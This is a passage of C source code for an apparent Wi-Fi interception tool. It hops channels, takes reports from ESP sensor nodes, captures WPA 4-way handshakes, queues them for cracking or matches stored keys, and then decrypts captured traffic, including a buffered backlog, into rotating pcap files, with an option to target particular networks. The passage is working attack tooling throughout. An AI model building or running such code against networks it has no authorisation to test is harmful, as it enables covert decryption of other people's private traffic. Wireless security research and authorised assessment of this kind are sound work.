     * and never mark it authoritative (freq_locked) — a broadcast-confirmed
     * channel from a beacon/SEEN always wins. */
    if (freq && !nt->freq) nt->freq=freq;
    int ni=(int)(nt-nets);
    /* mirror into the live handshake table so try_known_pmks / derive work */
    hs_t *hs=hs_get(bssid,sta);
    if (hs && !hs->complete) {
        memcpy(hs->anonce,anonce,32); hs->have_anonce=1;
        memcpy(hs->snonce,snonce,32); hs->have_snonce=1;
        if (!hs->mic_frame) hs->mic_frame=malloc(eapol_len);
        if (hs->mic_frame) { memcpy(hs->mic_frame,eapol,eapol_len); hs->mic_len=eapol_len;
                             memcpy(hs->mic,mic,16); hs->have_mic=1; }
        hs->ver=ver; hs->akm=nt->akm; hs->complete=1;
    }
    macfmt(bssid,bs); ssidfmt(nt->ssid,nt->ssid_len,ss);
    if (opt.use_store && eapol_len<=WD_HS_EAPOL_MAX)
        wd_store_put_hs(&store, bssid, sta, nt->ssid, nt->ssid_len,
                        nt->akm, (uint8_t)ver, anonce, snonce, mic, eapol, (uint16_t)eapol_len);
    if (!nt->cracked) {
        if (try_known_pmks(ni)) {           /* stored PMK verified the handshake */
            keyed=1; atomic_store(&keys_changed,1);
            offer_channel_lock(nt, ss);
        }
        else if (!nt->crack_queued && nt->ssid_len) {
            nt->crack_queued=1;
            memset(&jb,0,sizeof(jb)); jb.net_idx=ni;
            memcpy(jb.bssid,bssid,6); memcpy(jb.sta,sta,6);
            memcpy(jb.anonce,anonce,32); memcpy(jb.snonce,snonce,32); memcpy(jb.mic,mic,16);
            jb.miclen = (size_t)eapol_len<sizeof(jb.micframe)?(size_t)eapol_len:sizeof(jb.micframe);
            memcpy(jb.micframe,eapol,jb.miclen);
            jb.ver=ver; jb.akm=nt->akm;
            memcpy(jb.ssid,nt->ssid,32); jb.ssid_len=nt->ssid_len;
            enqueue=1;
        }
    }
    pthread_mutex_unlock(&g_lock);
    log_add("coordinator: handshake \"%s\" (%s) ch %d", ss[0]?ss:"<hidden>", bs, ch);
    if (keyed)   alert_set("KEYED \"%s\" from stored PMK (coordinator)", ss[0]?ss:"<hidden>");
    if (enqueue) enqueue_crack(&jb);
}

static void coordinator_node(const char *a)
{
    const char *fm=field(a,"mac"); if (!fm) return;
    char mac[13]; int i=0; while (fm[i] && fm[i]!=' ' && i<12){ mac[i]=fm[i]; i++; } mac[i]=0;
    const char *fst=field(a,"state");
    pthread_mutex_lock(&g_lock);
    esp_node *e=NULL;
    for (int k=0;k<g_nesp;k++) if(!strcmp(g_esp[k].mac,mac)){ e=&g_esp[k]; break; }
    if (!e && g_nesp<MAXESP) { e=&g_esp[g_nesp++]; memset(e,0,sizeof(*e)); snprintf(e->mac,sizeof(e->mac),"%s",mac); }
    if (e) {
        e->ch = field_int(a,"ch",e->ch);
        e->hs = (unsigned)field_int(a,"hs",(int)e->hs);
        e->up = (unsigned)field_int(a,"up",(int)e->up);
        if (fst){ int j=0; while(fst[j]&&fst[j]!=' '&&j<11){ e->state[j]=fst[j]; j++; } e->state[j]=0; }
        e->seen=time(NULL);
    }
    pthread_mutex_unlock(&g_lock);
}

static void coordinator_roster(const char *a)
{
    const char *fc=field(a,"chans");
    pthread_mutex_lock(&g_lock);
    g_nesp=0; memset(g_esp,0,sizeof(g_esp));   /* NODE lines that follow refill it */
    g_esp_chans[0]=0;
    if (fc){ int i=0; while(fc[i]&&fc[i]!=' '&&i<63){ g_esp_chans[i]=fc[i]; i++; } g_esp_chans[i]=0; }
    pthread_mutex_unlock(&g_lock);
}

static void coordinator_seen(const char *a)
{
    const char *fb=field(a,"bssid"), *fss=field(a,"ssid");
    uint8_t bssid[6]; int haveb = (fb && unhex(fb,bssid,6)==6);
    uint8_t ssid[32]; int sl=fss?unhex(fss,ssid,32):0; if(sl<0)sl=0;
    int ch=field_int(a,"ch",0); int freq = ch?wifi_chan_to_freq(ch):0;
    char ss[40]; ssidfmt(ssid,sl,ss);
    /* A SEEN is a beacon/probe the sensor heard while tuned to that channel, so
     * its channel is authoritative for this BSSID. Record it in the BSSID->
     * channel map so a later handshake's lock prompt uses it, not the sensor's
     * (possibly stale) channel at handshake-report time. */
    if (haveb) {
        pthread_mutex_lock(&g_lock);
        net_t *nt=net_get(bssid);
        if (nt) {
            nt->from_coordinator=1; nt->last_seen=time(NULL);
            if (sl && !nt->ssid_len) { memcpy(nt->ssid,ssid,sl); nt->ssid_len=sl; }
            if (freq) { nt->freq=freq; nt->freq_locked=1; }
        }
        pthread_mutex_unlock(&g_lock);
    }
    log_add("esp saw \"%s\" ch %d", ss[0]?ss:"<hidden>", ch);
}

static void coordinator_line(char *line)
{
    if      (!strncmp(line,"HS ",3))     coordinator_hs(line+3);
    else if (!strncmp(line,"NODE ",5))   coordinator_node(line+5);
    else if (!strncmp(line,"ROSTER ",7)) coordinator_roster(line+7);
    else if (!strncmp(line,"SEEN ",5))   coordinator_seen(line+5);
    else if (!strncmp(line,"LOG ",4))    log_add("esp: %s", line+4);
}

/* open the coordinator device; put a real serial port into raw 115200 8N1 */
static int coordinator_open(const char *path)
{
    /* read-write so we can push the per-channel busyness hint (DWELL) down to the
     * coordinator; fall back to read-only if the device won't open writable. */
    int fd=open(path, O_RDWR|O_NOCTTY|O_CLOEXEC);
    if (fd<0) fd=open(path, O_RDONLY|O_NOCTTY|O_CLOEXEC);
    if (fd<0) return -1;
    if (isatty(fd)) {
        struct termios t;
        if (tcgetattr(fd,&t)==0) {
            cfmakeraw(&t); cfsetispeed(&t,B115200); cfsetospeed(&t,B115200);
            t.c_cc[VMIN]=0; t.c_cc[VTIME]=2;   /* 0.2s read timeout */
            tcsetattr(fd,TCSANOW,&t);
        }
    }
    return fd;
}

/* push the current per-channel busyness down to the coordinator as a DWELL line
 * (weights 0..255, channels 1..13), then decay the tally toward a rolling view. */
static void coordinator_send_dwell(int fd)
{
    unsigned cnt[14]; unsigned mx=0;
    for (int c=1;c<=13;c++){ cnt[c]=atomic_load(&g_chan_frames[c]); if(cnt[c]>mx) mx=cnt[c]; }
    char line[160]; int o=snprintf(line,sizeof(line),"DWELL ");
    for (int c=1;c<=13;c++){
        unsigned w = mx ? (cnt[c]*255u/mx) : 0;
        o+=snprintf(line+o,sizeof(line)-o,"%s%u", c>1?",":"", w);
    }
    o+=snprintf(line+o,sizeof(line)-o,"\n");
    (void)!write(fd,line,(size_t)o);
    for (int c=1;c<=13;c++) atomic_store(&g_chan_frames[c], cnt[c]/2);   /* decay */
}

static void *coordinator_thread(void *arg)
{
    (void)arg;
    int fd=coordinator_open(opt.coordinator);
    if (fd<0) { log_add("coordinator: cannot open %s: %s", opt.coordinator, strerror(errno)); return NULL; }
    log_add("coordinator: listening on %s", opt.coordinator);
    char buf[8192]; size_t len=0; time_t last_dwell=0;
    while (!g_quit) {
        time_t now=time(NULL);
        if (now-last_dwell>=2) { last_dwell=now; coordinator_send_dwell(fd); }
        struct pollfd pfd={fd,POLLIN,0};
        int pr=poll(&pfd,1,250);
        if (pr<=0) continue;
        ssize_t n=read(fd, buf+len, sizeof(buf)-1-len);
        if (n<0) { if(errno==EINTR||errno==EAGAIN||errno==EWOULDBLOCK) continue; break; }
        if (n==0) { struct timespec ts={0,200*1000*1000}; nanosleep(&ts,NULL); continue; }
        len+=(size_t)n; buf[len]=0;
        char *start=buf, *nl;
        while ((nl=memchr(start,'\n',(size_t)((buf+len)-start)))) {
            *nl=0; char *cr=strchr(start,'\r'); if(cr)*cr=0;
            if (*start) coordinator_line(start);
            start=nl+1;
        }
        size_t rem=(size_t)((buf+len)-start);
        memmove(buf,start,rem); len=rem;
        if (len>=sizeof(buf)-1) len=0;   /* overlong line: resync */
    }
    close(fd);
    log_add("coordinator: stopped");
    return NULL;
}

/* ================================================================== */
/* output (hourly-rotated pcap of decrypted frames)                   */
/* ================================================================== */
static FILE *out_fp; static time_t out_open; static int out_linktype = DLT_RADIOTAP;
static char out_path[4096];

static void out_rotate(time_t now)
{
    if (out_fp && (now - out_open) < opt.rotate_secs) return;
    if (out_fp) { fclose(out_fp); log_add("rotated output -> %s", out_path); }
    mkdir(opt.outdir, 0755);
    struct tm tm; localtime_r(&now,&tm);
    snprintf(out_path,sizeof(out_path),"%s/wifi-%04d%02d%02d-%02d%02d%02d.pcap",
             opt.outdir, tm.tm_year+1900, tm.tm_mon+1, tm.tm_mday, tm.tm_hour, tm.tm_min, tm.tm_sec);
    out_fp = fopen(out_path,"wb");
    out_open = now;
    if (out_fp) {
        uint8_t gh[24]; uint32_t magic=0xa1b2c3d4u; memcpy(gh,&magic,4);
        uint16_t vj=2,vn=4; memcpy(gh+4,&vj,2); memcpy(gh+6,&vn,2);
        memset(gh+8,0,8); uint32_t snap=262144; memcpy(gh+16,&snap,4);
        uint32_t lt=out_linktype; memcpy(gh+20,&lt,4);
        fwrite(gh,1,24,out_fp); fflush(out_fp);
    }
}
static void out_write(const uint8_t *data, uint32_t len, uint64_t ts_sec, uint64_t ts_frac)
{
    time_t now=(time_t)ts_sec?(time_t)ts_sec:time(NULL);
    out_rotate(now);
    if (!out_fp) return;
    uint8_t hdr[16]; uint32_t s=(uint32_t)ts_sec,f=(uint32_t)ts_frac,l=len;
    memcpy(hdr,&s,4); memcpy(hdr+4,&f,4); memcpy(hdr+8,&l,4); memcpy(hdr+12,&l,4);
    fwrite(hdr,1,16,out_fp); fwrite(data,1,len,out_fp);
    atomic_fetch_add(&st_written,1);
}

/* ================================================================== */
/* decrypt one protected data frame and write it (shared by the live  */
/* path and the backlog drain). Returns 1 if written.                 */
/* ================================================================== */
static int decode_protected(const uint8_t *pkt, uint32_t caplen, int linktype,
                            uint64_t ts_sec, uint64_t ts_frac)
{
    int fcs, fo;
    int l2 = dot11_l2_offset(linktype, pkt, caplen, &fcs, &fo);
    if (l2 < 0 || (uint32_t)l2 > caplen) return 0;
    const uint8_t *mpdu = pkt + l2; uint32_t mlen = caplen - l2;
    if (fcs && mlen >= 4) mlen -= 4;
    dot11_t h;
    if (mlen < 24 || dot11_parse(mpdu, mlen, &h) != 0) return 0;
    if (h.type != 2 || !h.protected_) return 0;
    const uint8_t *ch = mpdu + h.hdrlen;
    if ((uint32_t)h.hdrlen+8 > mlen || !(ch[3]&0x20)) return 0;

    uint8_t bssid[6], sta[6]; dot11_bssid_sta(&h, bssid, sta);
    int group = h.a1[0] & 0x01; uint8_t keyid = ch[3]>>6;

    uint8_t tks[8][32]; uint8_t ciph[8]; int nk=0, ni;
    pthread_mutex_lock(&g_lock);
    net_t *nt=net_get(bssid); ni = nt?(int)(nt-nets):-1;
    if (!group) { for (int i=0;i<n_ukeys && nk<8;i++) if(!memcmp(ukeys[i].bssid,bssid,6)&&!memcmp(ukeys[i].sta,sta,6)){memcpy(tks[nk],ukeys[i].tk,32);ciph[nk]=ukeys[i].cipher;nk++;} }
    else        { for (int i=0;i<n_gkeys && nk<8;i++) if(!memcmp(gkeys[i].bssid,bssid,6)&&gkeys[i].idx==keyid){memcpy(tks[nk],gkeys[i].gtk,32);ciph[nk]=gkeys[i].cipher;nk++;} }
    pthread_mutex_unlock(&g_lock);
    if (nk==0) return 0;

    static __thread uint8_t pbuf[65536], fbuf[70000];
    int plen=-1;
    for (int i=0;i<nk && plen<0;i++) {
        if (ciph[i]!=WD_CIPHER_TKIP) plen=dot11_ccmp_decrypt(tks[i],&h,mpdu,mlen,pbuf);
        if (plen<0) plen=dot11_tkip_decrypt(tks[i],&h,mpdu,mlen,pbuf);
    }
    if (plen<0) return 0;

    uint32_t pos=0;
    memcpy(fbuf,pkt,l2); pos=l2;
    dot11_clear_fcs_flag(linktype, fbuf, l2);   /* FCS stripped: clear the flag (radiotap/PPI) */
    (void)fo;
    memcpy(fbuf+pos,mpdu,h.hdrlen); fbuf[pos+1]&=~0x40; pos+=h.hdrlen;
    memcpy(fbuf+pos,pbuf,plen); pos+=plen;
    out_write(fbuf,pos,ts_sec,ts_frac);
    atomic_fetch_add(&st_decrypted,1);
    if (ni>=0){ pthread_mutex_lock(&g_lock); nets[ni].dec_frames++; pthread_mutex_unlock(&g_lock); }
    return 1;
}

/* ---- backlog of pre-crack protected frames, drained once a key is found --- */
typedef struct { uint8_t bssid[6]; int linktype; uint64_t ts_sec, ts_frac; uint32_t len; uint8_t *data; } bl_t;
static bl_t *bl; static size_t bl_start, bl_end, bl_cap; static uint64_t bl_bytes;
static uint64_t bl_cap_bytes = 512ull<<20;       /* 512 MiB default */
static pthread_mutex_t bl_lock = PTHREAD_MUTEX_INITIALIZER;

static void backlog_add(const uint8_t b6[6], const uint8_t *pkt, uint32_t len,
                        int lt, uint64_t s, uint64_t f)
{
    pthread_mutex_lock(&bl_lock);
    while (bl_bytes + len > bl_cap_bytes && bl_end > bl_start) {
        bl_bytes -= bl[bl_start].len; free(bl[bl_start].data); bl_start++;
        atomic_fetch_add(&st_dropped,1);
    }
    if (bl_end == bl_cap) {
        if (bl_start > 0) { memmove(bl, bl+bl_start, (bl_end-bl_start)*sizeof(bl_t)); bl_end-=bl_start; bl_start=0; }
        else { bl_cap = bl_cap?bl_cap*2:8192; bl = realloc(bl, bl_cap*sizeof(bl_t)); }
    }
    bl_t *e=&bl[bl_end++]; memcpy(e->bssid,b6,6); e->len=len; e->linktype=lt; e->ts_sec=s; e->ts_frac=f;
    e->data=malloc(len); memcpy(e->data,pkt,len); bl_bytes+=len;
    pthread_mutex_unlock(&bl_lock);
}
/* called by the processor when keys change: decrypt+emit what we now can */
static void drain_backlog(void)
{
    pthread_mutex_lock(&bl_lock);
    size_t w = bl_start;
    for (size_t i=bl_start;i<bl_end;i++) {
        if (decode_protected(bl[i].data, bl[i].len, bl[i].linktype, bl[i].ts_sec, bl[i].ts_frac)) {
            bl_bytes -= bl[i].len; free(bl[i].data);
        } else { if (w!=i) bl[w]=bl[i]; w++; }
    }
    bl_end = w;
    pthread_mutex_unlock(&bl_lock);
}

/* ================================================================== */
/* frame processing                                                   */
/* ================================================================== */
static void process_frame(const uint8_t *pkt, uint32_t caplen, int linktype,
                          uint64_t ts_sec, uint64_t ts_frac)
{
    atomic_fetch_add(&st_captured, 1);
    int fcs, fo;
    int l2 = dot11_l2_offset(linktype, pkt, caplen, &fcs, &fo);
    if (l2 < 0 || (uint32_t)l2 > caplen) return;
    const uint8_t *mpdu = pkt + l2; uint32_t mlen = caplen - l2;
    if (fcs && mlen >= 4) mlen -= 4;
    dot11_t h;
    if (mlen < 24 || dot11_parse(mpdu, mlen, &h) != 0) return;

    /* Frequency this frame was heard on: prefer the radiotap channel carried in
     * the capture (so replayed pcaps show it too), else the live tuned freq. */
    int ffreq = dot11_radiotap_freq(linktype, pkt, caplen);
    if (!ffreq) ffreq = atomic_load(&g_cur_freq);
    { int fc = freq_to_chan(ffreq); if (fc >= 1 && fc <= 13) atomic_fetch_add(&g_chan_frames[fc], 1); }

    if (h.type == 0) {                                   /* management */
        if (h.subtype==8||h.subtype==5||h.subtype==0||h.subtype==2) {
            /* SSID / RSN */
            const uint8_t *bssid=h.a3;
            pthread_mutex_lock(&g_lock);
            net_t *nt=net_get(bssid);
            if (nt) {
                nt->last_seen=time(NULL);
                if (h.subtype==8) nt->beacons++;
                int ds_chan=0;
                int off=h.hdrlen;
                if (h.subtype==8||h.subtype==5) off+=12; else if(h.subtype==0) off+=4; else if(h.subtype==2) off+=10;
                while ((uint32_t)off+2<=mlen) {
                    uint8_t id=mpdu[off], ln=mpdu[off+1];
                    if ((uint32_t)off+2+ln>mlen) break;
                    const uint8_t *d=mpdu+off+2;
                    if (id==0 && ln<=32 && ln>0 && nt->ssid_len==0) { memcpy(nt->ssid,d,ln); nt->ssid_len=ln; }
                    else if (id==3  && ln>=1) ds_chan=d[0];             /* DS Parameter Set: home channel */
                    else if (id==61 && ln>=1 && !ds_chan) ds_chan=d[0]; /* HT Operation: primary channel (5 GHz) */
                    else if (id==48) { rsn_info_t ri={nt->akm,nt->pairwise,nt->group,nt->sae}; dot11_parse_rsn(&ri,d,ln,0);
                                       nt->akm=ri.akm; nt->pairwise=ri.pairwise; nt->group=ri.group; nt->sae=ri.sae; }
                    else if (id==221 && ln>=4 && d[0]==0x00&&d[1]==0x50&&d[2]==0xf2&&d[3]==0x01) {
                                       rsn_info_t ri={nt->akm,nt->pairwise,nt->group,nt->sae}; dot11_parse_rsn(&ri,d+4,ln-4,1);
                                       nt->akm=ri.akm; nt->pairwise=ri.pairwise; nt->group=ri.group; nt->sae=ri.sae; }
                    off+=2+ln;
                }
                /* The beacon states the AP's own channel: trust it and lock, so
                 * the TUI stops flapping as we hop past on adjacent channels. */
                int dsf = ds_chan ? wifi_chan_to_freq(ds_chan) : 0;
                if (dsf) { nt->freq=dsf; nt->freq_locked=1; }
                else if (!nt->freq_locked && ffreq) nt->freq=ffreq;
            }
            pthread_mutex_unlock(&g_lock);
        }
        return;
    }
    if (h.type != 2) return;                             /* only data from here */

    /* EAPOL? */
    uint32_t el;
    if (dot11_find_eapol(mpdu, h.hdrlen, mlen, &el)) {
        eapol_key_t ek;
        if (dot11_parse_eapol(mpdu, h.hdrlen, mlen, &ek)==0 && ek.pairwise) {
            uint8_t bssid[6], sta[6];
            if (ek.ack) { memcpy(bssid,h.a2,6); memcpy(sta,h.a1,6); }
            else        { memcpy(bssid,h.a1,6); memcpy(sta,h.a2,6); }
            job_t jb; int enqueue=0, keyed=0, just=0; char ss[40], bs[18];
            pthread_mutex_lock(&g_lock);
            net_t *nt0=net_get(bssid);
            if (nt0 && net_off_channel(nt0)) { pthread_mutex_unlock(&g_lock); return; }
            hs_t *hs=hs_get(bssid,sta);
            if (hs) {
                hs->ver=ek.ver;
                if (ek.ack && !ek.mic) { memcpy(hs->anonce,ek.nonce,32); hs->have_anonce=1; }
                else if (!ek.ack && ek.mic && !ek.install) {
                    if (ek.keydata_len>0){memcpy(hs->snonce,ek.nonce,32);hs->have_snonce=1;}
                    if (!hs->have_mic){ if(!hs->mic_frame)hs->mic_frame=malloc(ek.eapol_len);
                        memcpy(hs->mic_frame,ek.eapol,ek.eapol_len); hs->mic_len=ek.eapol_len;
                        memcpy(hs->mic,ek.mic_field,16); memset(hs->mic_frame+ek.mic_offset,0,16); hs->have_mic=1; }
                } else if (ek.ack && ek.mic && ek.install) {
                    memcpy(hs->anonce,ek.nonce,32); hs->have_anonce=1;
                    if (ek.keydata_len>0 && !hs->have_m3){ hs->m3_keydata=malloc(ek.keydata_len);
                        memcpy(hs->m3_keydata,ek.keydata,ek.keydata_len); hs->m3_keydata_len=ek.keydata_len;
                        memcpy(hs->m3_key_iv,ek.key_iv,16); hs->m3_encrypted=ek.encrypted; hs->have_m3=1; }
                }
                if (hs->have_anonce && hs->have_snonce && hs->have_mic && !hs->complete) {
                    hs->complete=1; just=1;
                    net_t *nt=net_get(bssid); int ni=(int)(nt-nets); nt->have_hs=1;
                    macfmt(bssid,bs); ssidfmt(nt->ssid,nt->ssid_len,ss);
                    /* persist the handshake so it can be cracked later with
                     * wifi-decrypt --crack even if we don't crack it now */
                    if (opt.use_store && hs->mic_len && hs->mic_len<=WD_HS_EAPOL_MAX)
                        wd_store_put_hs(&store, bssid, sta, nt->ssid, nt->ssid_len,
                                        nt->akm, hs->ver, hs->anonce, hs->snonce,
                                        hs->mic, hs->mic_frame, (uint16_t)hs->mic_len);
                    if (!nt->cracked) {
                        if (try_known_pmks(ni)) { keyed=1; atomic_store(&keys_changed,1); }
                        else if (!nt->crack_queued && nt->ssid_len) {
                            nt->crack_queued=1;
                            memset(&jb,0,sizeof(jb)); jb.net_idx=ni;
                            memcpy(jb.bssid,bssid,6); memcpy(jb.sta,sta,6);
                            memcpy(jb.anonce,hs->anonce,32); memcpy(jb.snonce,hs->snonce,32);
                            memcpy(jb.mic,hs->mic,16);
                            jb.miclen = hs->mic_len<sizeof(jb.micframe)?hs->mic_len:sizeof(jb.micframe);
                            memcpy(jb.micframe,hs->mic_frame,jb.miclen);
                            jb.ver=hs->ver; jb.akm=nt->akm;
                            memcpy(jb.ssid,nt->ssid,32); jb.ssid_len=nt->ssid_len;
                            enqueue=1;
                        }
                    }
                }
            }
            pthread_mutex_unlock(&g_lock);
            if (just) alert_set("EAPOL 4-way handshake  \"%s\" (%s)  STA %02x:%02x:%02x:%02x:%02x:%02x",
                                ss[0]?ss:"<hidden>", bs, sta[0],sta[1],sta[2],sta[3],sta[4],sta[5]);
            if (keyed) alert_set("KEYED \"%s\" from stored PMK (no crack needed)", ss[0]?ss:"<hidden>");
            if (enqueue) enqueue_crack(&jb);
        }
        return;                                          /* EAPOL not written to output */
    }

    if (!h.protected_) return;                           /* unencrypted data: skip */

    /* protected data: count, then decrypt or buffer for retro-decryption */
    uint8_t bssid[6], sta[6]; dot11_bssid_sta(&h, bssid, sta);
    int cracked=0, off=0;
    pthread_mutex_lock(&g_lock);
    net_t *nt=net_get(bssid);
    if (nt){ nt->data_frames++; nt->enc_frames++; nt->last_seen=time(NULL); if(ffreq && !nt->freq_locked && nt->freq==0) nt->freq=ffreq; cracked=nt->cracked; off=net_off_channel(nt); }
    pthread_mutex_unlock(&g_lock);
    if (off) return;                                     /* --strict-channel: adjacent-channel neighbour */

    if (!decode_protected(pkt, caplen, linktype, ts_sec, ts_frac) && !cracked)
        backlog_add(bssid, pkt, caplen, linktype, ts_sec, ts_frac);
}

/* ================================================================== */
/* frame ring (capture -> processor)                                  */
/* ================================================================== */
#define RING 8192
#define FRMAX 4096
typedef struct { uint8_t data[FRMAX]; uint32_t len; int linktype; uint64_t ts_sec, ts_frac; } slot_t;
static slot_t ring[RING];
static int r_head, r_tail, r_count;
static pthread_mutex_t r_lock = PTHREAD_MUTEX_INITIALIZER;
static pthread_cond_t  r_ne = PTHREAD_COND_INITIALIZER, r_nf = PTHREAD_COND_INITIALIZER;
static _Atomic int capture_done;   /* atomic: read unlocked by the main loop */

/* -o: a verbatim copy of every captured frame (link header + FCS, still
 * encrypted) written to a classic pcap, so the session can be decrypted later
 * with `wifi-decrypt`. Called only from ring_push, i.e. only on the single
 * capture/replay thread, so no lock is needed; closed in main after that thread
 * is joined. Opened lazily on the first frame, with that frame's linktype. */
static FILE *raw_fp; static int raw_lt = -1;
static void raw_write(const uint8_t *d, uint32_t len, int lt, uint64_t s, uint64_t f)
{
    if (!opt.raw_out) return;
    if (!raw_fp) {
        raw_fp = fopen(opt.raw_out, "wb");
        if (!raw_fp) { log_add("WARN: cannot write raw capture %s: %s", opt.raw_out, strerror(errno));
                       opt.raw_out = NULL; return; }
        raw_lt = lt;
        uint8_t gh[24]; uint32_t magic=0xa1b2c3d4u; memcpy(gh,&magic,4);
        uint16_t vj=2,vn=4; memcpy(gh+4,&vj,2); memcpy(gh+6,&vn,2);
        memset(gh+8,0,8); uint32_t snap=262144; memcpy(gh+16,&snap,4);
        uint32_t ltw=(uint32_t)lt; memcpy(gh+20,&ltw,4);
        fwrite(gh,1,24,raw_fp); fflush(raw_fp);
        log_add("raw capture -> %s (linktype %d)", opt.raw_out, lt);
    } else if (lt != raw_lt) {
        return;   /* mixed link types can't share one classic-pcap header; keep the first */
    }
    uint8_t hdr[16]; uint32_t sec=(uint32_t)s, frc=(uint32_t)f, l=len;
    memcpy(hdr,&sec,4); memcpy(hdr+4,&frc,4); memcpy(hdr+8,&l,4); memcpy(hdr+12,&l,4);
    fwrite(hdr,1,16,raw_fp); fwrite(d,1,len,raw_fp);
}

/* --bssid: keep a frame only if one of its 802.11 addresses (RA/TA/BSSID) is a
 * target. Applied in ring_push, so non-matching frames never reach the ring,
 * the raw -o capture, or the processor — focusing the radio's attention and
 * cutting load so target frames are less likely to be dropped under a flood. */
static int frame_bssid_wanted(const uint8_t *pkt, uint32_t caplen, int linktype)
{
    if (opt.n_bssid == 0) return 1;
    int fcs, fo;
    int l2 = dot11_l2_offset(linktype, pkt, caplen, &fcs, &fo);
    if (l2 < 0 || (uint32_t)l2 + 10 > caplen) return 0;   /* can't even read addr1 */
    const uint8_t *m = pkt + l2; uint32_t mlen = caplen - l2;
    const uint8_t *a1 = m + 4;
    const uint8_t *a2 = mlen >= 16 ? m + 10 : NULL;
    const uint8_t *a3 = mlen >= 22 ? m + 16 : NULL;
    for (int i = 0; i < opt.n_bssid; i++) {
        const uint8_t *b = opt.bssid[i];
        if (!memcmp(a1, b, 6)) return 1;
        if (a2 && !memcmp(a2, b, 6)) return 1;
        if (a3 && !memcmp(a3, b, 6)) return 1;
    }
    return 0;
}

static void ring_push(const uint8_t *d, uint32_t len, int lt, uint64_t s, uint64_t f, int block)
{
    if (!frame_bssid_wanted(d, len, lt)) { atomic_fetch_add(&st_filtered, 1); return; }
    raw_write(d, len, lt, s, f);   /* mirror the full frame to -o before any drop/truncation */
    if (len > FRMAX) len = FRMAX;
    pthread_mutex_lock(&r_lock);
    if (r_count == RING) {
        if (!block) { atomic_fetch_add(&st_dropped,1); pthread_mutex_unlock(&r_lock); return; }
        while (r_count == RING && !g_quit) pthread_cond_wait(&r_nf, &r_lock);
    }
    slot_t *s0=&ring[r_tail];
    memcpy(s0->data,d,len); s0->len=len; s0->linktype=lt; s0->ts_sec=s; s0->ts_frac=f;
    r_tail=(r_tail+1)%RING; r_count++;
    pthread_cond_signal(&r_ne);
    pthread_mutex_unlock(&r_lock);
}
static void *processor(void *arg)
{
    (void)arg;
    for (;;) {
        pthread_mutex_lock(&r_lock);
        while (r_count==0 && !capture_done) pthread_cond_wait(&r_ne,&r_lock);
        if (r_count==0 && capture_done) { pthread_mutex_unlock(&r_lock); break; }
        slot_t s = ring[r_head]; r_head=(r_head+1)%RING; r_count--;
        pthread_cond_signal(&r_nf);
        pthread_mutex_unlock(&r_lock);
        process_frame(s.data, s.len, s.linktype, s.ts_sec, s.ts_frac);
        if (atomic_exchange(&keys_changed, 0)) drain_backlog();
    }
    if (atomic_exchange(&keys_changed, 0)) drain_backlog();  /* final sweep */
    if (out_fp) fflush(out_fp);
    return NULL;
}

/* ================================================================== */
/* capture sources                                                    */
/* ================================================================== */
static int arphrd_to_dlt(int hatype)
{
#ifdef ARPHRD_IEEE80211_RADIOTAP
    if (hatype == ARPHRD_IEEE80211_RADIOTAP) return DLT_RADIOTAP;
#endif
#ifdef ARPHRD_IEEE80211_PRISM
    if (hatype == ARPHRD_IEEE80211_PRISM) return DLT_PRISM;
#endif
#ifdef ARPHRD_IEEE80211
    if (hatype == ARPHRD_IEEE80211) return DLT_IEEE802_11;
#endif
    return DLT_RADIOTAP;
}

/* channel hopper: cycle the monitor interface across its supported channels
 * (optionally scoped to one band) so a handshake on any channel is caught. */
static int freq_to_chan(int f)
{
    if (f==2484) return 14;
    if (f>=2412 && f<=2472) return (f-2407)/5;
    if (f>=5000 && f<5900)  return (f-5000)/5;
    if (f>=5955 && f<=7115) return (f-5950)/5;   /* 6 GHz */
    return 0;
}

static int g_hop_freqs[128], g_hop_n;
static void *channel_hopper(void *arg)
{
    (void)arg;
    if (g_hop_n <= 0) return NULL;
    int base = opt.dwell_ms > 0 ? opt.dwell_ms : 250;
    /* Smart dwell: a channel's dwell grows with how much traffic it carried
     * last cycle (an EMA of frames seen), capped at 4x base. Every channel is
     * still visited each cycle (round-robin), so quiet ones stay tracked. */
    double act[128] = {0};              /* per-channel frames/cycle, smoothed */
    int max_mult = 4;
    for (int i = 0; !g_quit; i++) {
        /* the coordinator lock prompt may pin us to one channel: stop hopping and
         * hold there until unpinned. */
        int pin = atomic_load(&g_pin_freq);
        if (pin) {
            if (atomic_load(&g_cur_freq) != pin && wifi_set_channel(opt.iface, pin) == 0)
                atomic_store(&g_cur_freq, pin);
            struct timespec th = { 0, 250*1000*1000 };
            nanosleep(&th, NULL);
            continue;
        }
        int idx = i % g_hop_n;
        int f = g_hop_freqs[idx];
        if (wifi_set_channel(opt.iface, f) == 0) atomic_store(&g_cur_freq, f);

        int dwell = base;
        if (opt.smart_dwell) {
            double mult = 1.0 + act[idx] / 40.0;          /* +1x per ~40 frames/cycle */
            if (mult > max_mult) mult = max_mult;
            dwell = (int)(base * mult);
        }

        unsigned long long before = atomic_load(&st_captured);
        struct timespec t = { dwell/1000, (long)(dwell%1000)*1000000L };
        nanosleep(&t, NULL);
        unsigned long long seen = atomic_load(&st_captured) - before;

        /* EMA so a transient burst doesn't pin us, and quiet decays us back */
        act[idx] = act[idx] * 0.6 + (double)seen * 0.4;
    }
    return NULL;
}

static void *capture_live(void *arg)
{
    (void)arg;
#ifdef __linux__
    int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (fd < 0) { log_add("socket(AF_PACKET) failed: %s (need root/CAP_NET_RAW)", strerror(errno)); g_quit=1; goto done; }
    unsigned ifidx = if_nametoindex(opt.iface);
    if (!ifidx) { log_add("interface %s not found", opt.iface); g_quit=1; close(fd); goto done; }
    struct sockaddr_ll sll; memset(&sll,0,sizeof(sll));
    sll.sll_family=AF_PACKET; sll.sll_protocol=htons(ETH_P_ALL); sll.sll_ifindex=(int)ifidx;
    if (bind(fd,(struct sockaddr*)&sll,sizeof(sll))<0){ log_add("bind failed: %s",strerror(errno)); g_quit=1; close(fd); goto done; }
    /* A receive timeout so recvfrom wakes periodically to check g_quit: pressing
     * 'q' only sets the flag in userspace and cannot interrupt a blocking syscall,
     * so without this the capture thread parks forever on a quiet channel and the
     * shutdown join hangs (only a signal like Ctrl-C would break out). */
    struct timeval rcvto = { 0, 250000 };   /* 250 ms */
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &rcvto, sizeof(rcvto));
    out_linktype = DLT_RADIOTAP;
    log_add("capturing on %s", opt.iface);
    uint8_t buf[FRMAX];
    while (!g_quit) {
        struct sockaddr_ll from; socklen_t fl=sizeof(from);
        ssize_t n=recvfrom(fd,buf,sizeof(buf),0,(struct sockaddr*)&from,&fl);
